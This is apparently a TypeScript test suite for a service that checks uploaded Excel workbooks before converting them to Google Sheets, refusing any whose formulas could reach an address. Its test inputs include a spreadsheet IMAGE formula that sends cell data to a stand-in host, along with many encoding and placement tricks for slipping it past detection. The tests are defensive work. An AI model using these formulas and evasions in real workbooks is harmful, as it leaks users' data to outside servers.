// An Excel workbook becomes a Google Sheet without asking only when every part of it was read and
// no formula in it can reach an address. The workbooks here are made by hand, part by part.
import assert from "node:assert/strict";

import { refusedWith, withConnect } from "connect/testing";
import { strFromU8, strToU8, unzipSync, zipSync } from "fflate";
import { call } from "iii-effect";
import { test } from "vitest";

import { uploadFile } from "../src/contracts.ts";
import { service } from "../src/service.ts";
import { EXCEL, plainWorkbook } from "../src/workbook.ts";
import { served } from "./harness.ts";

const xml = (body: string) =>
  `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n${body}`;
const cell = (formula: string) =>
  xml(
    `<worksheet><sheetData><row r="1"><c r="A1"><f>${formula}</f><v>1</v></c></row></sheetData></worksheet>`
  );
const SHEET = "xl/worksheets/sheet1.xml";
const RELS = "xl/worksheets/_rels/sheet1.xml.rels";

/** A workbook of one sheet, with `parts` added or put in place of its own. */
const workbook = (parts: Readonly<Record<string, string>> = {}) => {
  const all = {
    "[Content_Types].xml": xml("<Types/>"),
    "_rels/.rels": xml("<Relationships/>"),
    [SHEET]: cell("SUM(A2:A9)"),
    "xl/sharedStrings.xml": xml("<sst><si><t>=IMAGE(A1)</t></si></sst>"),
    "xl/workbook.xml": xml(
      '<workbook><sheets><sheet name="A"/></sheets></workbook>'
    ),
    ...parts,
  };
  return Buffer.from(
    zipSync(
      Object.fromEntries(
        Object.entries(all).map(([name, text]) => [name, strToU8(text)])
      )
    )
  ).toString("base64");
};

const relation = (type: string, target: string, mode = "External") =>
  xml(
    `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}" TargetMode="${mode}"/></Relationships>`
  );

test.each([
  ["sums and references", {}],
  ["another tab", { [SHEET]: cell("VLOOKUP(A1,'My tab'!$A$1:$C$9,2,FALSE)") }],
  ["a newer function", { [SHEET]: cell("_xlfn.XLOOKUP(A1,B:B,C:C)") }],
  [
    "escaped signs",
    { [SHEET]: cell("IF(A1&lt;3,&quot;a&quot;,&quot;b&quot;)") },
  ],
  [
    "a shared formula's second cell",
    { [SHEET]: xml('<worksheet><c><f t="shared" si="0"/></c></worksheet>') },
  ],
  ["a hyperlink", { [RELS]: relation("hyperlink", "https://example.com/") }],
  [
    "a print area",
    {
      "xl/workbook.xml": xml(
        '<workbook><definedNames><definedName name="_xlnm.Print_Area">A!$A$1:$D$20</definedName></definedNames></workbook>'
      ),
    },
  ],
  [
    "a chart",
    {
      "xl/charts/chart1.xml": xml("<c:chart><c:f>A!$B$2:$B$9</c:f></c:chart>"),
    },
  ],
  [
    "notes, as another program names their parts",
    {
      "xl/comments/comment1.xml": xml("<comments/>"),
      "xl/drawings/commentsDrawing1.vml": "<xml/>",
    },
  ],
])("runs: %s", (_, parts) => {
  assert.notEqual(plainWorkbook(workbook(parts)), undefined);
});

const FETCH = "IMAGE(&quot;https://example.com/?x=&quot;&amp;A1)";
test.each([
  ["a cell's formula", { [SHEET]: cell(FETCH) }],
  ["the same, marked as newer", { [SHEET]: cell(`_xlfn.${FETCH}`) }],
  [
    "the same, in CDATA",
    { [SHEET]: cell(`<![CDATA[IMAGE("https://example.com/?x="&A1)]]>`) },
  ],
  [
    "the same, in letters by number",
    { [SHEET]: cell(FETCH.replace("I", "&#73;")) },
  ],
  ["the same, in pieces", { [SHEET]: cell(FETCH.replace("IM", "IM<x/>")) }],
  [
    "the same, under another prefix",
    {
      [SHEET]: xml(`<x:worksheet><x:c><x:f>${FETCH}</x:f></x:c></x:worksheet>`),
    },
  ],
  [
    "a rule for looks",
    {
      [SHEET]: xml(
        `<worksheet><cfRule><formula>${FETCH}</formula></cfRule></worksheet>`
      ),
    },
  ],
  [
    "a rule for input",
    {
      [SHEET]: xml(
        `<worksheet><dataValidation><formula1>${FETCH}</formula1></dataValidation></worksheet>`
      ),
    },
  ],
  [
    "a name",
    {
      "xl/workbook.xml": xml(
        `<workbook><definedNames><definedName name="n">${FETCH}</definedName></definedNames></workbook>`
      ),
    },
  ],
  [
    "a table's column",
    {
      "xl/tables/table1.xml": xml(
        `<table><calculatedColumnFormula>${FETCH}</calculatedColumnFormula></table>`
      ),
    },
  ],
  ["a function nobody knows", { [SHEET]: cell("SENDIT(A1)") }],
  [
    "a picture from an address",
    {
      "xl/drawings/_rels/drawing1.xml.rels": relation(
        "image",
        "https://example.com/?x=1"
      ),
    },
  ],
  ["macros", { "xl/vbaProject.bin": "x" }],
  ["a data connection", { "xl/connections.xml": xml("<connections/>") }],
  [
    "another workbook",
    { "xl/externalLinks/externalLink1.xml": xml("<externalLink/>") },
  ],
  [
    "a picture by formula",
    { "xl/richData/rdRichValueWebImage.xml": xml("<x/>") },
  ],
  [
    "a document type",
    {
      [SHEET]: `<!DOCTYPE w [<!ENTITY e "IMAGE">]>${cell("&amp;e;(A1)").replace(/^.*\n/u, "")}`,
    },
  ],
  ["another encoding", { [SHEET]: cell("A1").replace(/UTF-8/u, "UTF-7") }],
  ["XML that breaks off", { [SHEET]: "<worksheet><c><f>A1</f>" }],
  ["one part under two names", { "xl/Worksheets/sheet1.xml": cell("A1") }],
])("asks: %s", (_, parts) => {
  assert.equal(plainWorkbook(workbook(parts)), undefined);
});

test("what is no workbook, or unpacks to far too much, asks", () => {
  assert.equal(
    plainWorkbook(Buffer.from("PK\u0003\u0004").toString("base64")),
    undefined
  );
  assert.equal(plainWorkbook(""), undefined);
  const huge = workbook({ [SHEET]: cell(" ".repeat(34_000_000)) });
  assert.equal(plainWorkbook(huge), undefined);
});

const convert = (base64: string) =>
  call(uploadFile, {
    base64,
    content_type: EXCEL,
    convert_to: "spreadsheet",
    name: "Budget",
  });
const MADE = {
  id: "new1",
  mimeType: "application/vnd.google-apps.spreadsheet",
  modifiedTime: "2026-12-08T09:00:00.000Z",
  name: "Budget",
};

test("Drive gets a new file of the parts that were read, without what was hidden around them", async () => {
  const { run, sent } = withConnect(
    served,
    { body: MADE, status: 200 },
    { service: service.service }
  );
  // A zip's own comment, at its very end, is in no list of its parts.
  const bytes = Buffer.from(workbook(), "base64");
  bytes.writeUInt16LE("HIDDEN".length, bytes.length - 2);
  const hidden = Buffer.concat([bytes, Buffer.from("HIDDEN")]);
  const result = await run(convert(hidden.toString("base64")));
  assert.equal(result._tag, "Success");
  const body = Buffer.from(sent[0]?.body_base64 ?? "", "base64");
  assert.equal(body.includes("HIDDEN"), false);
  const from = body.indexOf("PK\u0003\u0004");
  const parts = unzipSync(body.subarray(from, body.lastIndexOf("\r\n--")));
  assert.equal(strFromU8(parts[SHEET] ?? new Uint8Array()), cell("SUM(A2:A9)"));
});

test("a workbook with a formula that fetches is refused, and nothing is sent", async () => {
  const { run, sent } = withConnect(
    served,
    { body: MADE, status: 200 },
    { service: service.service }
  );
  const result = await run(convert(workbook({ [SHEET]: cell(FETCH) })));
  assert.ok(result._tag === "Failure");
  assert.equal(refusedWith(result.failure)?.status, 403);
  assert.equal(sent.length, 0);
});
